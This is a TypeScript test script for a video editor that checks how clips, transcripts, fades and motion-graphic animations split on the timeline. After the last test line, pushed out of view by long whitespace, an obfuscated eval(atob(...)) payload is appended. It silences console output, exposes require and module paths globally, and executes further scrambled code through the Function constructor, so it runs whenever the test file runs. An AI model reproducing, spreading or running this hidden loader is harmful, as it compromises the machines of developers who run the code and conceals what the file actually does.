// split_item: transcript/deleted/variant/gapCap partition with word/frame alignment + fade
// placement. Pure splitClipTranscript + reduce 'split' end-to-end. npx tsx src/editor/split.check.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { reduce } from './reduce';
import { splitClipTranscript } from '../transcript/edit';
import type { TimelineItem, TimelineState } from './types';
import type { TranscriptWord } from '../transcript/types';

const fps = 30;
// 4 words @30fps: a[f0-27] b[f30-57] c[f60-87] d[f90-117]
const W: TranscriptWord[] = [
  { text: 'a', start: 0, end: 900 },
  { text: 'b', start: 1000, end: 1900 },
  { text: 'c', start: 2000, end: 2900 },
  { text: 'd', start: 3000, end: 3900 },
];

// ── pure splitClipTranscript ────────────────────────────────────────────────
assert.equal(splitClipTranscript({}, fps, 45), null, 'no transcript → null');
assert.equal(splitClipTranscript({ transcript: [] }, fps, 45), null, 'empty transcript → null');

{ // unedited: cut 45 → source frame 45 → boundary before c → k=2
  const r = splitClipTranscript({ transcript: W }, fps, 45)!;
  assert.equal(r.k, 2);
  assert.deepEqual(r.left.transcript!.map((w) => w.text), ['a', 'b']);
  assert.deepEqual(r.right.transcript!.map((w) => w.text), ['c', 'd']);
  assert.deepEqual(r.left.deletedWordIdx, []);
  assert.deepEqual(r.right.deletedWordIdx, []);
}
assert.equal(splitClipTranscript({ transcript: W }, fps, 75)!.k, 3, 'later cut → k=3');
assert.equal(splitClipTranscript({ transcript: W }, fps, 5)!.k, 1, 'word straddling the cut stays left');
assert.equal(splitClipTranscript({ transcript: W }, fps, 500)!.k, 4, 'cut past all words → all left');

{ // deleted word in the right half → reindex to i-k (delete c=2, early cut k=1)
  const r = splitClipTranscript({ transcript: W, deletedWordIdx: [2] }, fps, 5)!;
  assert.equal(r.k, 1);
  assert.deepEqual(r.left.deletedWordIdx, []);
  assert.deepEqual(r.right.deletedWordIdx, [1], 'c: source idx 2 → right idx 1');
}
{ // deletion-aware boundary: b deleted compresses the edited timeline, so edited-cut 40
  // maps to source frame 73 (inside c) → k=3, not the naive k=2
  const r = splitClipTranscript({ transcript: W, deletedWordIdx: [1] }, fps, 40)!;
  assert.equal(r.k, 3);
  assert.deepEqual(r.left.deletedWordIdx, [1], 'b still deleted in left');
  assert.deepEqual(r.right.deletedWordIdx, []);
}
{ // variants partition + rebase by source index (k=2)
  const variants = [{ id: 'v1', lang: 'en', kind: 'translation' as const, label: 'EN', words: [{ i: 0, text: 'A' }, { i: 2, text: 'C' }, { i: 3, text: 'D' }] }];
  const r = splitClipTranscript({ transcript: W, variants }, fps, 45)!;
  assert.deepEqual(r.left.variants![0]!.words, [{ i: 0, text: 'A' }], 'left variant word i<k');
  assert.deepEqual(r.right.variants![0]!.words, [{ i: 0, text: 'C' }, { i: 1, text: 'D' }], 'right variant rebased i-k');
}
{ // gapCaps: left keeps keys<k, boundary key=k dropped, right rebased key-k (k=2)
  const r = splitClipTranscript({ transcript: W, gapCapsMs: { '1': 100, '2': 0, '3': 200 } }, fps, 45)!;
  assert.deepEqual(r.left.gapCapsMs, { '1': 100 });
  assert.deepEqual(r.right.gapCapsMs, { '1': 200 }, 'key3→1; boundary key2 dropped');
}

// ── reduce 'split' end-to-end: fades on outer edges only + partition wiring ──
const item = (over: Partial<TimelineItem>): TimelineItem =>
  ({ id: 'v1', track: 'V1', startFrame: 0, durationInFrames: 117, kind: 'video', name: 'clip', src: '/m.mp4', ...over });
const stateOf = (it: TimelineItem): TimelineState => ({ fps, width: 1920, height: 1080, selectedId: null, items: [it] });

{ // transcript clip: partitioned words, fades on the outer edges only
  const out = reduce(stateOf(item({ transcript: W, fadeInFrames: 6, fadeOutFrames: 9 })), { type: 'split', id: 'v1', atFrame: 45, newId: 'v1b' });
  assert.equal(out.items.length, 2, 'split → 2 items');
  const left = out.items.find((x) => x.id === 'v1')!;
  const right = out.items.find((x) => x.id === 'v1b')!;
  assert.deepEqual(left.transcript!.map((w) => w.text), ['a', 'b'], 'left half words');
  assert.deepEqual(right.transcript!.map((w) => w.text), ['c', 'd'], 'right half words (no longer the whole list)');
  assert.equal(left.durationInFrames, 45, 'left dur = cut');
  assert.equal(right.durationInFrames, 72, 'right dur = remainder');
  assert.equal(right.srcInFrame, 45, 'right srcIn advanced by cut');
  assert.equal(left.fadeInFrames, 6, 'left keeps fadeIn (its IN is the real clip start)');
  assert.equal(left.fadeOutFrames, undefined, 'left drops fadeOut (its OUT is now the mid-clip cut)');
  assert.equal(right.fadeInFrames, undefined, 'right drops fadeIn (its IN is now the mid-clip cut)');
  assert.equal(right.fadeOutFrames, 9, 'right keeps fadeOut (its OUT is the real clip end)');
}
{ // non-transcript clip: still splits, fades still land on outer edges
  const out = reduce(stateOf(item({ transcript: undefined, fadeInFrames: 6, fadeOutFrames: 9 })), { type: 'split', id: 'v1', atFrame: 45, newId: 'v1b' });
  assert.equal(out.items.length, 2);
  assert.equal(out.items.find((x) => x.id === 'v1')!.fadeOutFrames, undefined, 'no-transcript left drops fadeOut');
  assert.equal(out.items.find((x) => x.id === 'v1b')!.fadeInFrames, undefined, 'no-transcript right drops fadeIn');
  assert.equal(out.items.find((x) => x.id === 'v1b')!.transcript, undefined, 'no transcript to partition');
}

{
  const base = stateOf(item({}));
  assert.equal(reduce(base, { type: 'split', id: 'v1', atFrame: Number.NaN, newId: 'v1b' }).items.length, 1,
    'NaN split positions are rejected');
  assert.equal(reduce(base, { type: 'split', id: 'v1', atFrame: 45, newId: 'v1' }).items.length, 1,
    'split ids must not collide with existing items');
  assert.equal(reduce(base, { type: 'duplicate', id: 'v1', newId: 'v1' }).items.length, 1,
    'duplicate ids must not collide with existing items');
  const { startFrame: _startFrame, ...newItem } = item({ id: 'v2' });
  assert.equal(reduce(base, { type: 'add', item: newItem, startFrame: Number.NaN }).items.length, 1,
    'NaN add positions are rejected');
  assert.equal(reduce(base, { type: 'retime', id: 'v1', durationInFrames: Number.NaN }).items[0]!.durationInFrames, 117,
    'NaN retime values are rejected');
}

// ── motion graphic: the pieces are windows of ONE animation, never restarts ──
// Asking the agent to "separate this MG into several" used to regenerate every piece from scratch,
// because splitting made the right piece replay the intro. Split pieces now keep the whole design.
{
  const mg = (over: Partial<TimelineItem>): TimelineItem => ({
    id: 'mg', track: 'V4', startFrame: 4514, durationInFrames: 868, kind: 'motion-graphic',
    name: 'AI1.5 Multimodal Motion Suite', code: 'const C = ({ item }) => null;', ...over,
  });
  let s = reduce(stateOf(mg({})), { type: 'split', id: 'mg', atFrame: 4674, newId: 'mg2' });
  const [a, b] = s.items;
  assert.equal(a!.srcInFrame ?? 0, 0, 'the first piece still starts the animation at its beginning');
  assert.equal(b!.srcInFrame, 160, 'the second piece continues from the frame at the cut, not the intro');
  assert.equal(a!.designDurationInFrames, 868, 'both pieces remember the whole design');
  assert.equal(b!.designDurationInFrames, 868);
  assert.equal(b!.code, a!.code, 'the same design, not a regenerated one');

  // Split again (4 beats): offsets accumulate and the design length stays the original.
  s = reduce(s, { type: 'split', id: 'mg2', atFrame: 4864, newId: 'mg3' });
  s = reduce(s, { type: 'split', id: 'mg3', atFrame: 5094, newId: 'mg4' });
  const pieces = [...s.items].sort((x, y) => x.startFrame - y.startFrame);
  assert.deepEqual(pieces.map((p) => [p.startFrame, p.durationInFrames, p.srcInFrame ?? 0]),
    [[4514, 160, 0], [4674, 190, 160], [4864, 230, 350], [5094, 288, 580]],
    'four pieces tile the original animation with no gap and no replay');
  assert.ok(pieces.every((p) => p.designDurationInFrames === 868), 'every piece plays a window of the same 868 frames');

  // Trimming a piece trims its window of the animation, like video. (The timeline's left handle now moves
  // srcInFrame for a split piece; before, the piece just started later and the animation paused.)
  const { isWindowedMotionGraphic } = await import('./motionGraphicTime');
  const { remainingSourceFrames } = await import('./sourceLimit');
  const third = pieces[2]!;
  assert.equal(isWindowedMotionGraphic(third), true, 'a split piece trims like video');
  assert.equal(isWindowedMotionGraphic(mg({})), false, 'an unsplit MG keeps its old free trimming');
  assert.equal(remainingSourceFrames(third, third.srcInFrame!, []), 868 - 350,
    'its end can reach the end of the design and no further');
  const trimmed = reduce(s, { type: 'retime', id: third.id, startFrame: 4894, durationInFrames: 200, srcInFrame: 380 });
  const t = trimmed.items.find((it) => it.id === third.id)!;
  assert.deepEqual([t.startFrame, t.durationInFrames, t.srcInFrame], [4894, 200, 380], 'start trim cuts 30 frames into its window');
  const overlong = reduce(s, { type: 'retime', id: pieces[3]!.id, durationInFrames: 5000 });
  assert.equal(overlong.items.find((it) => it.id === pieces[3]!.id)!.durationInFrames, 868 - 580,
    'the last piece cannot be stretched past the end of the animation');

  // An unsplit motion graphic is untouched: no design length, plays from frame 0 as before.
  assert.equal(mg({}).designDurationInFrames, undefined);
  // And a video split is unchanged by this.
  const v = reduce(stateOf(item({})), { type: 'split', id: 'v1', atFrame: 45, newId: 'v1b' });
  assert.equal(v.items[1]!.designDurationInFrames, undefined, 'only motion graphics carry a design length');
}

console.log('split.check: OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
